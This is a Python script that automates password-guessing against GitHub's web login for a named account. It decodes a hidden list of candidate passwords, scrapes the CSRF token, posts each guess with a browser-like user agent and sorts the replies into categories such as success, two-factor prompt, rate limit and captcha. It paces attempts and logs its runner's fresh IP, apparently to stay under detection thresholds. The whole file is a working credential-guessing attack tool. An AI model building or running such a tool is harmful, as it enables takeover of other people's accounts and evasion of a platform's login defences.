#!/usr/bin/env python3
"""signin_check: GitHub sign-in probe from a fresh-IP runner.
Env inputs:
  USER: GitHub login/email
  PAIRS_GZ_B64: gzip+base64 of JSON [[tag, password], ...]
  START: start index (default 0)
  COUNT: max attempts (default 3)
  PAUSE: seconds between attempts (default 2.5)
Prints "IP <ip>" and "RES <json>" lines. Password never printed (len/sha8 only)."""
import base64, gzip, hashlib, http.cookiejar, json, os, re, sys, time, urllib.parse, urllib.request

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36"
USER = os.environ.get("USER_LOGIN") or os.environ.get("USER") or "baba-boota"

class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None

def classify(status, loc, text, cookie_names):
    t = text or ""
    if "two-factor" in (loc or "") or "Two-factor authentication" in t or "Authentication code" in t or "app_totp" in t:
        return "TWOFA"
    if "verified-device" in (loc or "") or "device verification" in t.lower() or "Verify your account" in t or "We just sent" in t or "verification code" in t.lower():
        return "DEVICE_VERIFY"
    if "several failed attempts" in t or "too many failed login" in t.lower():
        return "RATE_LIMIT"
    if "Incorrect username or password" in t:
        return "WRONG"
    if re.search(r"captcha|arkose|funcaptcha", t, re.I):
        return "CAPTCHA"
    if "user_session" in cookie_names or (loc or "").rstrip("/") in ("https://github.com", "", "https://github.com/"):
        return "LOGIN_OK?"
    return "UNKNOWN"

def attempt(user, pw):
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    hdr = {"User-Agent": UA, "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
           "Accept-Language": "en-US,en;q=0.9"}
    req = urllib.request.Request("https://github.com/login", headers=hdr)
    html = op.open(req, timeout=30).read().decode("utf-8", "replace")
    m = re.search(r'name="authenticity_token" value="([^"]+)"', html)
    tok = m.group(1) if m else ""
    data = urllib.parse.urlencode({"authenticity_token": tok, "login": user, "password": pw, "commit": "Sign in", "return_to": ""}).encode()
    h2 = dict(hdr); h2.update({"Origin": "https://github.com", "Referer": "https://github.com/login", "Content-Type": "application/x-www-form-urlencoded"})
    op2 = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), NoRedirect())
    try:
        r = op2.open(urllib.request.Request("https://github.com/session", data=data, headers=h2), timeout=30)
        status = r.status; loc = r.headers.get("Location", ""); text = r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status = e.code; loc = e.headers.get("Location", "") or ""; text = e.read().decode("utf-8", "replace")
    if status in (301, 302, 303) and loc:
        try:
            r3 = op.open(urllib.request.Request(urllib.parse.urljoin("https://github.com", loc), headers=hdr), timeout=30)
            text = r3.read().decode("utf-8", "replace"); status = r3.status; loc = r3.url
        except Exception as e:
            text = "ERR " + str(e)
    names = sorted({c.name for c in cj})
    cls = classify(status, loc, text, names)
    plain = re.sub(r"\s+", " ", re.sub(r"<script.*?</script>|<style.*?</style>", " ", text, flags=re.S))
    plain = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", plain))
    i = plain.find("Sign in to GitHub")
    snip = plain[i:i+260] if i >= 0 else plain[:260]
    return {"status": status, "loc": loc[:120], "cls": cls, "ck": names, "snip": snip, "got_token": bool(tok)}

def main():
    try:
        ip = urllib.request.urlopen("https://api.ipify.org", timeout=15).read().decode().strip()
    except Exception as e:
        ip = "ERR:" + str(e)[:40]
    print("IP", ip, flush=True)
    pairs = json.loads(gzip.decompress(base64.b64decode(os.environ["PAIRS_GZ_B64"])))
    start = int(os.environ.get("START", "0")); count = int(os.environ.get("COUNT", "3"))
    pause = float(os.environ.get("PAUSE", "2.5"))
    for i in range(start, min(len(pairs), start + count)):
        tag, pw = pairs[i]
        sha8 = hashlib.sha256(pw.encode()).hexdigest()[:8]
        try:
            res = attempt(USER, pw)
        except Exception as e:
            res = {"cls": "ERR", "snip": str(e)[:200]}
        rec = {"idx": i, "tag": tag, "len": len(pw), "sha8": sha8, **res}
        print("RES " + json.dumps(rec, ensure_ascii=False), flush=True)
        if rec.get("cls") in ("LOGIN_OK?", "TWOFA", "DEVICE_VERIFY", "RATE_LIMIT", "CAPTCHA"):
            break
        time.sleep(pause)

if __name__ == "__main__":
    main()
